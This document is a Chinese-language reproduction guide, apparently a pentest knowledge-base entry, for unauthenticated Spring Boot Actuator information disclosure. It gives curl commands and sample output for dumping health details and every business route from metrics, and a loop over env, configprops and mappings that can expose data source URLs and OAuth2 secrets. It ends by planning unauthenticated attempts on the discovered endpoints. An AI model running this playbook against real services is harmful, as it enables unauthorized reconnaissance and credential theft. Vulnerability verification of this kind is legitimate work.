# Spring Boot Actuator 未授权信息泄露 —— 复现流程

## 前置条件
- 目标为 Spring Boot 微服务架构，业务面（/v1/...）被 Spring Security OAuth2 保护，无 token 返回 401。
- 目标公网可达（部分主机直连会被 ingress 断连，需重试 2–3 次）。
- 无需任何凭据 / Cookie / token。
- 本机若挂系统 HTTP 代理 / fake-ip：curl 必须 `--noproxy '*'`，Python 用 `trust_env=False`。

## 步骤 1：Actuator 索引匿名可读（一击定性）

    curl -sk --noproxy '*' -A 'Mozilla/5.0' -w '\n%{http_code} %{size_download}\n' \
         https://<HOST>/actuator

判据：HTTP 200，body 形如

    {"_links":{"self":{...},"info":{...},"health":{...},
               "health-path":{...},"metrics":{...},
               "metrics-requiredMetricName":{...}}}

## 步骤 2：/actuator/health 泄露 DB 类型 + 部署路径 + 磁盘容量

    curl -sk --noproxy '*' https://<HOST>/actuator/health

实测回显特征：

    {"components":{
       "db":{"details":{"database":"PostgreSQL","validationQuery":"isValid()"},"status":"UP"},
       "diskSpace":{"details":{"total":21395124224,"free":9982074880,
                               "threshold":10485760,"path":"/app/.","exists":true},
                    "status":"UP"}},
     "status":"UP"}

价值：数据库类型/版本线、部署绝对路径前缀（可用于后续 LFI / 日志路径推断）、磁盘水位。
同一实例的 health-path 索引里若还有 db / diskSpace 子端点为 200，可进一步取 details。

## 步骤 3（核心）：/actuator/metrics/http.server.requests 导出全量业务路由

    curl -sk --noproxy '*' -o m.json \
         https://<HOST>/actuator/metrics/http.server.requests

    python3 - <<'EOF'
    import json
    d = json.load(open('m.json'))
    for t in d.get('availableTags', []):
        if t.get('tag') == 'uri':
            print('\n'.join(sorted(t['values'])))
    EOF

实测回显特征（fincore 服务，22 条）：

    {"availableTags":[{...,"tag":"uri","values":[
      "/v1/ledger-account","/v1/project","/v1/account-role","/v1/dere-period",
      "/v1/dere-credential","/v1/accountant","/v1/dere-setting","/v1/dere-event",
      "/v1/ocr-capture","/v1/consortium-gl/status","/v1/accounting-entity",
      "/v1/dere-event/{uuid}/xml","/v1/financial-title/kpi",
      "/v1/financial-title/open-items","/v1/cost-center", ...]}]}

iam 服务（17 条）含：

    /v1/user-role/tenant/{uuid-tenant}
    /v1/user-control/menu
    /v1/company/{uuidcompany}/user-account/{uuid}
    /v1/swagger-login

master 服务含 `/v1/system-config/config-key/{key}`。

说明：`http.server.requests` 是 Micrometer 的 HTTP 服务端计时器，其 tag `uri`
记录**每个实际命中过的 Spring MVC 映射模板**。因此这一步等价于拿到该服务的
mappings 表，只是不需要 /actuator/mappings 暴露。

注意：availableTags 为空时说明实例冷启动（还没处理过请求）。可先对几条业务 URL
发请求（即便返回 401 也会被计时器记录），再读一次 metrics。

## 步骤 4：对照实验（必须做，用于证明"鉴权不一致"而非"整站无鉴权"）

    curl -sk --noproxy '*' -D - https://<HOST>/v1/ledger-account

实测：HTTP/2 401，content-length: 0 —— 业务面 OAuth2 正常生效。
结论：actuator 端点没有接入同一套 Spring Security 过滤链，属于配置遗漏。

## 步骤 5：扩展抓取（按需）

    for p in env configprops mappings beans threaddump loggers \
             metrics/http.client.requests metrics/disk.free; do
      echo "== $p"
      curl -sk --noproxy '*' -w '\n%{http_code} %{size_download}\n' \
           "https://<HOST>/actuator/$p" | head -c 2000; echo
    done

- `http.client.requests` 的 uri + clientName 标签可反推该服务调用的其它微服务名与内网地址。
- `mappings` 存在时直接给出全量 Spring MVC 映射（含 HTTP 方法与参数类型）。
- `env` / `configprops` 存在时可能直接拿到数据源 URL、OAuth2 client secret（此时应升级为 high/critical）。

## 失败常见原因
1. 没加 `--noproxy '*'` → 命中本机代理页，得到假的 200。
2. 目标已收紧：/actuator 返回 403/404 → 转向 /actuator/health 单点或带上下文前缀的路径。
3. 仅精确放行 /actuator/health（其余端点 401）→ 只能拿 health 类情报，参考知识库中
   「Spring Boot Actuator 仅精确放行 health 时的利用边界（实测阴性）」条目，止损转业务面。

## 产出用途
把多服务的 uri 清单按服务聚合，形成靶表；重点无 token 试：
`/v1/*/tenant/{uuid}`、`/v1/*/{id}`、`/v1/*/config-key/{key}` 这类带路径变量的接口，
以及清单里出现的 `swagger-login`、`open-items`、`xml` 导出类接口。